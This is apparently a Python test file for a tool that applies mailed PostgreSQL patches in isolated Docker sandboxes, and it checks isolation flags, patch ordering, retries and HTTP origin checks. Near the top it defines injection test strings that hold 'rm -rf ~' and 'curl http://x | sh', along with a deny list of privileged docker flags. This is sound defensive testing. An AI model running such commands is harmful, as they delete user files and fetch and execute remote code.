"""Docker sandboxes, with a fake docker that records what it is asked.

Run with: python3 -m unittest discover -s tests
"""

import io
import json
import os
import subprocess
import sys
import tarfile
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from helpers import PATCH_V1, PATCH_V2, MailBase            # noqa: E402
from pgthreads import sandbox, tools                        # noqa: E402
from pgthreads.patch import NotFound                        # noqa: E402
from pgthreads.sandbox import (Docker, Result, SandboxError,  # noqa: E402
                               Sandboxes, Unavailable, _Keep, order_patches)
from pgthreads.server import Server                         # noqa: E402

EVIL_NAME = 'v1-0001-$(touch /tmp/pwned);rm -rf ~.patch'
EVIL_SUBJECT = 'BUG #1: `id` && curl http://x | sh'


class FakeDocker:
    """Answers like docker would.  `rules` is a list of (test, Result or
    function) tried in order; test is a list of words that must all be in
    the argument list, in that order, or a function of the arguments."""

    def __init__(self, exe='/usr/bin/docker'):
        self.exe = exe
        self.calls = []
        self.rules = []
        self.running = set()
        self.image = True
        self.daemon = True
        self.head = 'abcdef0123456789'          # master in the container
        self.newest = 'fedcba9876543210'        # what git fetch would get
        self.networks = {}                      # container: networks

    def when(self, test, result):
        self.rules.insert(0, (test, result))

    @staticmethod
    def _match(test, args):
        if callable(test):
            return test(args)
        k = 0
        for w in args:
            if k < len(test) and w == test[k]:
                k += 1
        return k == len(test)

    def run(self, args, input=None, timeout=None, limit=None):
        self.calls.append({'args': list(args), 'input': input,
                           'timeout': timeout, 'limit': limit})
        for test, res in self.rules:
            if self._match(test, args):
                return res(args) if callable(res) else res
        if not self.daemon:
            return Result(1, 'Cannot connect to the Docker daemon at '
                             'unix:///var/run/docker.sock. Is it running?')
        a0 = args[0]
        if a0 == 'version':
            return Result(0, '29.0.0\n')
        if args[:2] == ['image', 'inspect']:
            if not self.image:
                return Result(1, 'Error: No such image')
            return Result(0, json.dumps([{'Id': 'sha256:abc', 'Size': 1.2e9,
                                          'Created': '2026-12-05T10:00:00'}]))
        if a0 == 'run':
            name = args[args.index('--name') + 1]
            self.running.add(name)
            self.networks[name] = int(args[args.index('--network') + 1]
                                      != 'none')
            self.head = 'abcdef0123456789'      # a new one from the image
            return Result(0, 'f00d\n')
        if args[:2] == ['network', 'disconnect']:
            self.networks[args[-1]] = 0
            return Result(0, '')
        if a0 == 'inspect' and '{{len .NetworkSettings.Networks}}' in args:
            return Result(0, '%d\n' % self.networks.get(args[-1], 0))
        if a0 == 'ps':
            fmt = '%s\n' if '{{.Names}}' in args else '%s\trunning\n'
            return Result(0, ''.join(fmt % n for n in sorted(self.running)))
        if a0 == 'inspect':
            return Result(0, '1\n' if args[-1] in self.running else '\n')
        if a0 == 'rm':
            self.running.discard(args[-1])
            return Result(0, args[-1] + '\n')
        if a0 == 'exec' and 'git' in args and 'log' in args and \
                '--format=%H %cs' in args:
            return Result(0, self.head + ' 2026-12-05\n')
        if a0 == 'exec' and 'FETCH_HEAD' in args:
            self.head = self.newest
            return Result(0, '')
        if a0 == 'exec' and 'rev-list' in args:
            return Result(0, '300\n')
        return Result(0, '')

    # what the tests look at

    def argvs(self):
        return [c['args'] for c in self.calls]

    def execs(self):
        """The command run inside the container of each docker exec."""
        out = []
        for a in self.argvs():
            if a[0] == 'exec':
                k = next(i for i, w in enumerate(a)
                         if w.startswith(sandbox.PREFIX))
                out.append(a[k + 1:])
        return out

    def ran(self, *words):
        return [c for c in self.execs() if c[:len(words)] == list(words)]


class Base(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.docker = FakeDocker()
        self.sb = Sandboxes(self.tmp.name, docker=self.docker,
                            image='pgthreads-sandbox:test',
                            limits={'memory': '2g', 'cpus': 2, 'pids': 1000,
                                    'max': 2})

    def tearDown(self):
        for t in list(self.sb._threads.values()):
            t.join(10)
        self.tmp.cleanup()

    def make(self, patches=None, **kw):
        patches = patches or [(EVIL_NAME, PATCH_V1.encode()),
                              ('v1-0002-second.patch', PATCH_V2.encode())]
        return self.sb.create(patches, wait=True, **kw)

    def step(self, st, name):
        st = self.sb.status(st['name'])
        return next(s for s in st['steps'] if s['name'] == name)


class CreateTest(Base):
    def test_ready_and_isolated(self):
        st = self.make(topic='bug-1', set_id='v1', subject=EVIL_SUBJECT)
        st = self.sb.status(st['name'])
        self.assertEqual(st['state'], 'ready', st)
        self.assertRegex(st['name'], r'^pgthreads-sb-[0-9a-f]{6}$')
        self.assertEqual([s['state'] for s in st['steps']], ['ok'] * 6)
        self.assertIn('docker exec -it %s psql' % st['name'],
                      st['commands']['psql'])

        run = next(a for a in self.docker.argvs() if a[0] == 'run')
        joined = ' '.join(run)
        for flag in ('--network none', '--cap-drop ALL', '--memory 2g',
                     '--memory-swap 2g', '--cpus 2', '--pids-limit 1000',
                     '--security-opt no-new-privileges', '--user pg',
                     '--label org.pgthreads.sandbox=1'):
            self.assertIn(flag, joined)
        for argv in self.docker.argvs():
            self.assertTrue(all(isinstance(a, str) for a in argv), argv)
            for bad in ('--privileged', '-v', '--volume', '--mount',
                        '--cap-add', '--pid', '--ipc', '--network=host'):
                self.assertNotIn(bad, argv)
            self.assertNotIn('docker.sock', ' '.join(argv))
            # nothing that came in a mail is on a command line
            self.assertNotIn('touch', ' '.join(argv))
            self.assertNotIn(EVIL_SUBJECT, ' '.join(argv))
            self.assertNotIn('second.patch', ' '.join(argv))
        net = run[run.index('--network') + 1]
        self.assertEqual(net, 'none')

    def test_patches_go_in_as_a_tar_on_stdin(self):
        self.make()
        cp = next(c for c in self.docker.calls if c['args'][0] == 'cp')
        self.assertEqual(cp['args'][1], '-')
        self.assertTrue(cp['args'][2].endswith(':/tmp'))
        with tarfile.open(fileobj=io.BytesIO(cp['input'])) as tar:
            names = tar.getnames()
            self.assertEqual(names, ['pgthreads-patches',
                                     'pgthreads-patches/0001.patch',
                                     'pgthreads-patches/0002.patch'])
            self.assertEqual(tar.extractfile('pgthreads-patches/0001.patch')
                             .read(), PATCH_V1.encode())
            self.assertEqual(tar.getmember('pgthreads-patches/0002.patch')
                             .mode, 0o644)
        # applied in order, by the made-up names
        self.assertEqual([c[-1] for c in self.docker.ran('git', 'am')
                          if c[2] != '--abort'],
                         ['/tmp/pgthreads-patches/0001.patch',
                          '/tmp/pgthreads-patches/0002.patch'])

    def test_falls_back_to_git_apply(self):
        self.docker.when(['exec', 'git', 'am', '--3way',
                          '/tmp/pgthreads-patches/0001.patch'],
                         Result(128, 'Patch is empty.'))
        st = self.make()
        st = self.sb.status(st['name'])
        self.assertEqual(st['state'], 'ready')
        self.assertEqual([a['how'] for a in st['applied']],
                         ['git apply', 'git am'])
        self.assertTrue(self.docker.ran('git', 'am', '--abort'))
        # git am makes its own commit; the fallback needs one
        self.assertEqual(len(self.docker.ran('git', 'commit')), 1)

    def test_patch_that_does_not_apply(self):
        self.sb.limits['refresh'] = False
        self.docker.when(['exec', 'git', 'am', '--3way',
                          '/tmp/pgthreads-patches/0002.patch'],
                         Result(128, 'error: patch failed: src/foo.c:10'))
        self.docker.when(['exec', 'git', 'apply'],
                         Result(1, 'error: src/foo.c: patch does not apply'))
        self.docker.when(['exec', 'patch', '--dry-run'],
                         Result(1, 'checking file src/foo.c\n'
                                   'Hunk #1 FAILED at 10.\n'
                                   '1 out of 1 hunk FAILED\n'))
        st = self.make()
        st = self.sb.status(st['name'])
        self.assertEqual(st['state'], 'failed')
        apply = self.step(st, 'apply')
        self.assertEqual(apply['state'], 'failed')
        s = apply['summary']
        self.assertIn('Patch 2 of 2 (v1-0002-second.patch)', s)
        self.assertIn('abcdef012345', s)            # the base commit
        self.assertIn('Hunk #1 FAILED at 10.', s)
        self.assertIn('patch does not apply', s)
        self.assertIn('Hunk #1 FAILED at 10.', apply['log'])
        self.assertEqual([x['state'] for x in st['steps'][3:]],
                         ['skipped'] * 3)
        self.assertEqual(st['error'], s)
        self.assertFalse(self.docker.ran('ninja'))
        # the dry run failed, so the real patch run never happened
        self.assertEqual([c for c in self.docker.ran('patch')
                          if '--dry-run' not in c], [])
        # a failed one keeps its container, so it can be looked at
        self.assertIn(st['name'], self.docker.running)
        with open(os.path.join(self.sb.dir, st['name'], 'apply.log')) as f:
            self.assertIn('1 out of 1 hunk FAILED', f.read())

    def test_build_failure_names_the_error(self):
        self.docker.when(['exec', 'ninja'], Result(1, (
            '[1/4] Compiling C object int8.c.o\n'
            'FAILED: src/backend/postgres_lib.a.p/utils_adt_int8.c.o\n'
            '\x1b[01m\x1b[K../src/int8.c:15:21:\x1b[m\x1b[K \x1b[01;31m\x1b[K'
            'error: \x1b[m\x1b[Kexpected expression before ‘;’\n'
            'ninja: build stopped: subcommand failed.\n')))
        st = self.make()
        st = self.sb.status(st['name'])
        b = self.step(st, 'build')
        self.assertEqual((st['state'], b['state']), ('failed', 'failed'))
        self.assertIn('../src/int8.c:15:21: error: expected expression',
                      b['summary'])
        self.assertNotIn('\x1b', b['summary'] + b['log'])
        self.assertFalse(self.docker.ran('initdb'))

    def test_server_failure_shows_its_log(self):
        self.docker.when(['exec', 'pg_ctl'], Result(1, 'pg_ctl: could not '
                                                       'start server'))
        self.docker.when(['exec', 'tail'], Result(0, 'TRAP: failed '
                                                     'Assert("x")\n'))
        st = self.make()
        s = self.step(st, 'server')
        self.assertEqual(s['state'], 'failed')
        self.assertIn('TRAP: failed Assert', s['summary'])

    def test_at_most_max_sandboxes(self):
        self.make()
        self.make()
        n = len(self.docker.argvs())
        with self.assertRaises(SandboxError) as cm:
            self.make()
        self.assertIn('at most 2', str(cm.exception))
        self.assertFalse([a for a in self.docker.argvs()[n:]
                          if a[0] == 'run'])

    def test_needs_the_image(self):
        self.docker.image = False
        with self.assertRaises(Unavailable) as cm:
            self.make()
        self.assertIn('sandbox image build', str(cm.exception))
        self.assertFalse([a for a in self.docker.argvs() if a[0] == 'run'])

    def test_no_patch(self):
        with self.assertRaises(SandboxError):
            self.sb.create([], wait=True)

    def test_async_create_is_followed_by_status(self):
        gate = threading.Event()

        def slow(args):
            gate.wait(5)
            return Result(0, '')
        self.docker.when(['exec', 'ninja'], slow)
        st = self.sb.create([('a.patch', b'x')])
        self.assertEqual(st['state'], 'creating')
        deadline = time.time() + 5
        while self.step(st, 'build')['state'] != 'running':
            self.assertLess(time.time(), deadline)
            time.sleep(0.01)
        gate.set()
        self.assertEqual(self.sb.status(st['name'], wait=5)['state'],
                         'ready')

    def test_interrupted_when_its_maker_is_gone(self):
        st = self.make()
        p = subprocess.Popen([sys.executable, '-c', 'pass'])
        p.wait()
        raw = self.sb._load(st['name'])
        raw.update(state='creating', pid=p.pid)
        self.sb._save(raw)
        self.assertEqual(self.sb.status(st['name'])['state'], 'interrupted')

    def test_container_gone(self):
        st = self.make()
        self.docker.running.clear()
        self.assertEqual(self.sb.status(st['name'])['state'], 'gone')

    def test_not_gone_before_its_container_starts(self):
        gate = threading.Event()
        seen = []

        def slow_run(args):
            seen.append(self.sb.status(name)['state'])
            gate.set()
            self.docker.running.add(name)
            return Result(0, 'f00d\n')
        self.docker.when(['run'], slow_run)
        st = self.sb.create([('a.patch', b'x')])
        name = st['name']
        gate.wait(5)
        self.assertEqual(self.sb.status(name, wait=5)['state'], 'ready')
        self.assertEqual(seen, ['creating'])


class ExecTest(Base):
    def setUp(self):
        Base.setUp(self)
        self.name = self.make()['name']
        self.docker.calls.clear()

    def test_runs_bash_with_a_timeout_inside(self):
        self.docker.when(['exec', 'timeout'], Result(0, ' 1\n'))
        r = self.sb.exec(self.name, "psql -c 'select 1'; echo $HOME", 10)
        self.assertEqual((r['exit_code'], r['output'], r['timed_out']),
                         (0, ' 1\n', False))
        call = self.docker.calls[-1]
        self.assertEqual(self.docker.execs()[-1],
                         ['timeout', '-k', '5', '10', 'bash', '-c',
                          "psql -c 'select 1'; echo $HOME"])
        self.assertGreater(call['timeout'], 10)
        self.assertEqual(call['limit'], sandbox.EXEC_LIMIT)
        self.assertNotIn('-i', call['args'])

    def test_stdin(self):
        self.sb.exec(self.name, 'psql', 10, stdin='select 1;\n')
        call = self.docker.calls[-1]
        self.assertIn('-i', call['args'])
        self.assertEqual(call['input'], b'select 1;\n')

    def test_timeout_inside(self):
        self.docker.when(['exec', 'timeout'], Result(124, 'start\n'))
        r = self.sb.exec(self.name, 'sleep 100', 2)
        self.assertTrue(r['timed_out'])
        self.assertEqual(r['exit_code'], 124)
        self.assertEqual(r['output'], 'start\n')
        self.assertIn('2 seconds', r['note'])

    def test_docker_hangs(self):
        self.docker.when(['exec', 'timeout'], Result(None, '', timed_out=True))
        r = self.sb.exec(self.name, 'sleep 100', 2)
        self.assertTrue(r['timed_out'])
        self.assertIsNone(r['exit_code'])

    def test_timeout_is_clamped(self):
        self.sb.exec(self.name, 'true', 10 ** 9)
        self.assertEqual(self.docker.execs()[-1][3],
                         str(sandbox.MAX_EXEC_TIMEOUT))
        self.sb.exec(self.name, 'true', -5)
        self.assertEqual(self.docker.execs()[-1][3], '1')
        with self.assertRaises(SandboxError):
            self.sb.exec(self.name, 'true', 'soon')

    def test_only_our_containers(self):
        for name in ('postgres', 'pgthreads-sb-../x', 'pgthreads-sb-ABCDEF',
                     None):
            with self.assertRaises(NotFound):
                self.sb.exec(name, 'id')
        self.assertEqual(self.docker.calls, [])
        # right shape of name, but no label: someone else's container
        with self.assertRaises(NotFound):
            self.sb.exec('pgthreads-sb-123456', 'id')
        self.assertNotIn('exec', [a[0] for a in self.docker.argvs()])
        self.assertIn('inspect', [a[0] for a in self.docker.argvs()])

    def test_empty_command(self):
        with self.assertRaises(SandboxError):
            self.sb.exec(self.name, '  ')

    def test_destroy(self):
        out = self.sb.destroy(self.name)
        self.assertTrue(out['container_removed'])
        self.assertIn(['rm', '-f', self.name], self.docker.argvs())
        self.assertFalse(os.path.exists(self.sb._path(self.name)))
        self.assertFalse(os.path.exists(os.path.join(self.sb.dir,
                                                     self.name)))
        with self.assertRaises(NotFound):
            self.sb.status(self.name)
        with self.assertRaises(NotFound):
            self.sb.destroy(self.name)

    def test_destroy_leaves_other_containers_alone(self):
        self.docker.calls.clear()
        with self.assertRaises(NotFound):
            self.sb.destroy('pgthreads-sb-999999')
        self.assertFalse([a for a in self.docker.argvs() if a[0] == 'rm'])


class RetryTest(Base):
    """A patch that does not apply to the image's master is tried once more
    on the newest master, in a new container that is online only while it
    fetches."""

    def fail_on_old_master(self):
        old = 'abcdef0123456789'
        self.docker.when(
            lambda a: a[0] == 'exec' and 'am' in a and '--3way' in a and
            self.docker.head == old, Result(128, 'patch failed'))
        self.docker.when(
            lambda a: a[0] == 'exec' and 'apply' in a and
            self.docker.head == old, Result(1, 'patch does not apply'))
        self.docker.when(
            lambda a: a[0] == 'exec' and '--dry-run' in a and
            self.docker.head == old, Result(1, 'Hunk #1 FAILED at 7.'))

    def test_applies_on_the_newest_master(self):
        self.fail_on_old_master()
        st = self.sb.status(self.make()['name'])
        self.assertEqual(st['state'], 'ready', st.get('error'))
        self.assertEqual([(s['name'], s['state']) for s in st['steps']], [
            ('start', 'ok'), ('copy', 'ok'), ('apply', 'retried'),
            ('refresh', 'ok'), ('reapply', 'ok'), ('build', 'ok'),
            ('initdb', 'ok'), ('server', 'ok')])
        self.assertEqual(st['refreshed_from'], 'abcdef0123456789')
        self.assertEqual(st['base'], 'fedcba9876543210')
        self.assertIn('Hunk #1 FAILED at 7.', st['steps'][2]['summary'])
        argvs = self.docker.argvs()
        runs = [a for a in argvs if a[0] == 'run']
        self.assertEqual([r[r.index('--network') + 1] for r in runs],
                         ['none', 'bridge'])
        # the second container is online only before the patches go in
        k_run = argvs.index(runs[1])
        k_fetch = next(i for i, a in enumerate(argvs) if 'fetch' in a)
        k_cut = argvs.index(['network', 'disconnect', '--force', 'bridge',
                             st['name']])
        k_check = next(i for i, a in enumerate(argvs) if
                       '{{len .NetworkSettings.Networks}}' in a)
        k_cp = [i for i, a in enumerate(argvs) if a[0] == 'cp']
        self.assertEqual(len(k_cp), 2)
        self.assertLess(k_run, k_fetch)
        self.assertLess(k_fetch, k_cut)
        self.assertLess(k_cut, k_check)
        self.assertLess(k_check, k_cp[1])
        self.assertEqual(self.docker.networks[st['name']], 0)
        # the first container is gone; the sandbox has one
        self.assertIn(['rm', '-f', st['name']], argvs)

    def test_does_not_apply_to_the_newest_either(self):
        self.fail_on_old_master()
        self.docker.when(['exec', 'patch', '--dry-run'],
                         Result(1, 'Hunk #3 FAILED at 99.'))
        self.docker.when(['exec', 'git', 'am'], Result(128, 'no'))
        self.docker.when(['exec', 'git', 'apply'], Result(1, 'no'))
        st = self.sb.status(self.make()['name'])
        self.assertEqual(st['state'], 'failed')
        re = next(s for s in st['steps'] if s['name'] == 'reapply')
        self.assertEqual(re['state'], 'failed')
        self.assertIn('newest master either', re['summary'])
        self.assertIn('another branch', re['summary'])
        self.assertIn('Hunk #3 FAILED at 99.', re['summary'])
        self.assertFalse(self.docker.ran('ninja'))

    def test_master_is_already_the_newest(self):
        self.fail_on_old_master()
        self.docker.newest = self.docker.head
        st = self.sb.status(self.make()['name'])
        self.assertEqual(st['state'], 'failed')
        r = next(s for s in st['steps'] if s['name'] == 'refresh')
        self.assertIn('already has the newest master', r['summary'])
        self.assertIn('Hunk #1 FAILED at 7.', r['summary'])
        self.assertEqual(len([a for a in self.docker.argvs()
                              if a[0] == 'cp']), 1)

    def test_fetch_fails(self):
        self.fail_on_old_master()
        self.docker.when(['exec', 'git', 'fetch'],
                         Result(128, 'Could not resolve host: github.com'))
        st = self.sb.status(self.make()['name'])
        r = next(s for s in st['steps'] if s['name'] == 'refresh')
        self.assertEqual(r['state'], 'failed')
        self.assertIn('fetching the newest master failed', r['summary'])
        self.assertIn('Could not resolve host', r['log'])
        self.assertEqual(self.docker.networks[st['name']], 0)
        self.assertEqual(len([a for a in self.docker.argvs()
                              if a[0] == 'cp']), 1)

    def test_no_patch_while_the_network_is_still_up(self):
        self.fail_on_old_master()
        self.docker.when(['network', 'disconnect'], Result(1, 'denied'))
        st = self.sb.status(self.make()['name'])
        self.assertEqual(st['state'], 'failed')
        r = next(s for s in st['steps'] if s['name'] == 'refresh')
        self.assertIn('off the network', r['summary'])
        self.assertEqual(len([a for a in self.docker.argvs()
                              if a[0] == 'cp']), 1)
        self.assertNotIn(st['name'], self.docker.running)

    def test_can_be_turned_off(self):
        self.fail_on_old_master()
        self.sb.limits['refresh'] = False
        st = self.sb.status(self.make()['name'])
        self.assertEqual([s['name'] for s in st['steps']], list(
            sandbox.STEPS))
        self.assertFalse([a for a in self.docker.argvs()
                          if 'fetch' in a])


class DockerMissingTest(Base):
    def test_no_docker_binary(self):
        self.docker.exe = None
        c = self.sb.check(fresh=True)
        self.assertFalse(c['ok'])
        self.assertIn('Docker Desktop', c['hint'])
        self.assertIn('works without it', c['hint'])
        self.assertEqual(self.sb.overview()['sandboxes'], [])
        with self.assertRaises(Unavailable) as cm:
            self.make()
        self.assertEqual(cm.exception.status, 503)
        self.assertEqual(self.docker.calls, [])

    def test_daemon_down(self):
        self.docker.daemon = False
        c = self.sb.check(fresh=True)
        self.assertFalse(c['ok'])
        self.assertIn('Cannot connect to the Docker daemon', c['error'])
        self.assertIn('DOCKER_HOST', c['hint'])
        with self.assertRaises(Unavailable):
            self.sb.exec('pgthreads-sb-123456', 'id')


class ImageTest(Base):
    def test_build_sends_the_dockerfile_on_stdin(self):
        b = self.sb.build_image(wait=True)
        self.assertEqual(b['state'], 'ok')
        call = next(c for c in self.docker.calls if c['args'][0] == 'build')
        self.assertEqual(call['args'][-1], '-')
        self.assertIn('pgthreads-sandbox:test', call['args'])
        with open(sandbox.DOCKERFILE, 'rb') as f:
            self.assertEqual(call['input'], f.read())

    def test_dockerfile_needs_no_context(self):
        with open(sandbox.DOCKERFILE) as f:
            lines = [l.split()[0] for l in f if l.strip() and
                     not l.startswith('#') and not l.startswith(' ')]
        self.assertNotIn('COPY', lines)
        self.assertNotIn('ADD', lines)
        self.assertIn('USER', lines)

    def test_build_failure(self):
        self.docker.when(['build'], Result(1, '#9 ERROR: process did not '
                                              'complete successfully'))
        b = self.sb.build_image(wait=True)
        self.assertEqual(b['state'], 'failed')
        self.assertIn('ERROR', b['error'])

    def test_remove_refuses_while_sandboxes_exist(self):
        self.make()
        with self.assertRaises(SandboxError):
            self.sb.remove_image()
        self.assertFalse([a for a in self.docker.argvs() if a[:2] ==
                          ['image', 'rm']])


class OrderTest(unittest.TestCase):
    def names(self, files):
        chosen, skipped = order_patches([(n, b'') for n in files])
        return [n for n, _ in chosen], [n for n, _ in skipped]

    def test_numbered(self):
        self.assertEqual(self.names(['v4-0002-b.patch', 'v4-0001-a.patch']),
                         (['v4-0001-a.patch', 'v4-0002-b.patch'], []))

    def test_back_branch_copies_are_left_out(self):
        self.assertEqual(self.names([
            'v1-REL_19-0001-x.patch', 'v1-master-0001-x.patch',
            'v1-REL_17-0001-x.patch']),
            (['v1-master-0001-x.patch'],
             ['v1-REL_19-0001-x.patch', 'v1-REL_17-0001-x.patch']))
        self.assertEqual(self.names([
            'v2-0001-Fix-REL_16.patch.txt', 'v2-0001-Fix-.patch']),
            (['v2-0001-Fix-.patch'], ['v2-0001-Fix-REL_16.patch.txt']))

    def test_only_back_branch_files(self):
        self.assertEqual(self.names(['fix-REL_17.patch']),
                         (['fix-REL_17.patch'], []))

    def test_unnumbered_keep_mail_order(self):
        self.assertEqual(self.names(['b.diff', 'a.diff']),
                         (['b.diff', 'a.diff'], []))


class RealProcessTest(unittest.TestCase):
    """The Docker class itself, with python standing in for docker."""

    def setUp(self):
        self.d = Docker(exe=sys.executable)

    def test_output_and_code(self):
        r = self.d.run(['-c', 'import sys; print("out"); '
                              'print("err", file=sys.stderr); sys.exit(3)'])
        self.assertEqual(r.code, 3)
        self.assertIn('out', r.out)
        self.assertIn('err', r.out)

    def test_stdin(self):
        r = self.d.run(['-c', 'import sys; print(sys.stdin.read().upper())'],
                       input=b'hello')
        self.assertEqual(r.out.strip(), 'HELLO')

    def test_timeout_kills(self):
        t = time.time()
        r = self.d.run(['-c', 'import time; time.sleep(30)'], timeout=0.5)
        self.assertTrue(r.timed_out)
        self.assertIsNone(r.code)
        self.assertLess(time.time() - t, 10)

    def test_output_is_capped(self):
        r = self.d.run(['-c', 'print("a" * 300000 + "END")'], limit=1000)
        self.assertLess(len(r.out), 1200)
        self.assertTrue(r.out.startswith('aaa'))
        self.assertIn('END', r.out)
        self.assertIn('left out', r.out)
        self.assertGreater(r.truncated, 290000)

    def test_keep(self):
        k = _Keep(10)
        for c in (b'0123', b'4567', b'89ab', b'cdef'):
            k.add(c)
        self.assertEqual(k.dropped, 6)
        self.assertTrue(k.text().startswith('01234'))
        self.assertTrue(k.text().endswith('bcdef'))

    def test_missing_binary(self):
        with self.assertRaises(Unavailable):
            Docker(exe='/nonexistent/docker').run(['version'])


class Wired(MailBase):
    """sandbox_* over MCP and /api/sandbox over HTTP, on a real App."""

    BUG = 'bug-19999'

    def setUp(self):
        MailBase.setUp(self)
        self.src.sync()
        self.app.submit_patch(self.BUG, 'v1-0001-fix.patch', PATCH_V1, 'tom')
        self.app.submit_patch(self.BUG, 'v2-0001-fix.patch', PATCH_V2, 'tom')
        self.docker = FakeDocker()
        self.sb = Sandboxes(self.src.data_dir, docker=self.docker)
        sandbox._managers[self.src.data_dir] = self.sb

    def tearDown(self):
        for t in list(self.sb._threads.values()):
            t.join(10)
        sandbox._managers.pop(self.src.data_dir, None)
        MailBase.tearDown(self)

    def call(self, name, args):
        r = tools.handle(self.app, {'jsonrpc': '2.0', 'id': 1,
                                    'method': 'tools/call',
                                    'params': {'name': name,
                                               'arguments': args}})
        text = r['result']['content'][0]['text']
        if r['result']['isError']:
            raise AssertionError(text)
        return json.loads(text)

    def test_mcp(self):
        r = tools.handle(self.app, {'jsonrpc': '2.0', 'id': 1,
                                    'method': 'tools/list'})
        names = [t['name'] for t in r['result']['tools']]
        for n in ('sandbox_create', 'sandbox_status', 'sandbox_exec',
                  'sandbox_destroy'):
            self.assertIn(n, names)
        out = self.call('sandbox_create', {'topic': '19999'})
        self.assertEqual(out['patches'], ['v2-0001-fix.patch'])
        st = self.call('sandbox_status', {'name': out['name'],
                                          'wait_seconds': 5})
        self.assertEqual((st['state'], st['topic'], st['set']),
                         ('ready', self.BUG, 'local-2'))
        cp = next(c for c in self.docker.calls if c['args'][0] == 'cp')
        with tarfile.open(fileobj=io.BytesIO(cp['input'])) as tar:
            self.assertEqual(tar.extractfile('pgthreads-patches/0001.patch')
                             .read().decode(), PATCH_V2)
        self.docker.when(['exec', 'timeout'], Result(0, 'two\n'))
        r = self.call('sandbox_exec', {'name': out['name'],
                                       'command': 'psql -c "select 2"'})
        self.assertEqual(r['output'], 'two\n')
        self.assertEqual(len(self.call('sandbox_status', {})), 1)
        self.call('sandbox_destroy', {'name': out['name']})
        self.assertEqual(self.call('sandbox_status', {}), [])

    def test_mcp_pick_files(self):
        out = self.call('sandbox_create', {'topic': self.BUG, 'set': 'local-1',
                                           'files': ['v1-0001-fix.patch']})
        self.assertEqual(out['patches'], ['v1-0001-fix.patch'])
        r = tools.handle(self.app, {'jsonrpc': '2.0', 'id': 1,
                                    'method': 'tools/call',
                                    'params': {'name': 'sandbox_create',
                                               'arguments': {
                                                   'topic': self.BUG,
                                                   'files': ['nope']}}})
        self.assertTrue(r['result']['isError'])

    def test_http(self):
        srv = Server(self.app, '127.0.0.1', 0)
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            def req(path, body=None, headers=None):
                h = dict(headers or {})
                data = None
                if body is not None:
                    data = json.dumps(body).encode()
                    h['Content-Type'] = 'application/json'
                r = urllib.request.Request(
                    'http://127.0.0.1:%d%s' % (port, path), data=data,
                    headers=h)
                try:
                    with urllib.request.urlopen(r, timeout=10) as resp:
                        return resp.status, json.loads(resp.read().decode())
                except urllib.error.HTTPError as e:
                    return e.code, json.loads(e.read().decode())

            code, o = req('/api/sandbox?topic=' + self.BUG)
            self.assertEqual(code, 200)
            self.assertTrue(o['docker']['ok'])
            self.assertTrue(o['image']['present'])
            # another web page cannot make one
            code, o = req('/api/sandbox/create', {'topic': self.BUG},
                          {'Origin': 'http://evil.example'})
            self.assertEqual(code, 403)
            code, o = req('/api/sandbox', headers={'Host': 'evil.example'})
            self.assertEqual(code, 403)
            self.assertFalse([a for a in self.docker.argvs()
                              if a[0] == 'run'])
            code, o = req('/api/sandbox/create', {'topic': self.BUG},
                          {'Origin': 'http://127.0.0.1:%d' % port})
            self.assertEqual(code, 200, o)
            st = self.sb.status(o['name'], wait=5)
            self.assertEqual(st['state'], 'ready')
            self.docker.daemon = False
            self.sb.check(fresh=True)
            code, o = req('/api/sandbox')
            self.assertEqual(code, 200)
            self.assertFalse(o['docker']['ok'])
            code, o = req('/api/sandbox/create', {'topic': self.BUG})
            self.assertEqual(code, 503)
            self.assertIn('Docker daemon', o['error'])
        finally:
            srv.shutdown()
            srv.server_close()


if __name__ == '__main__':
    unittest.main()
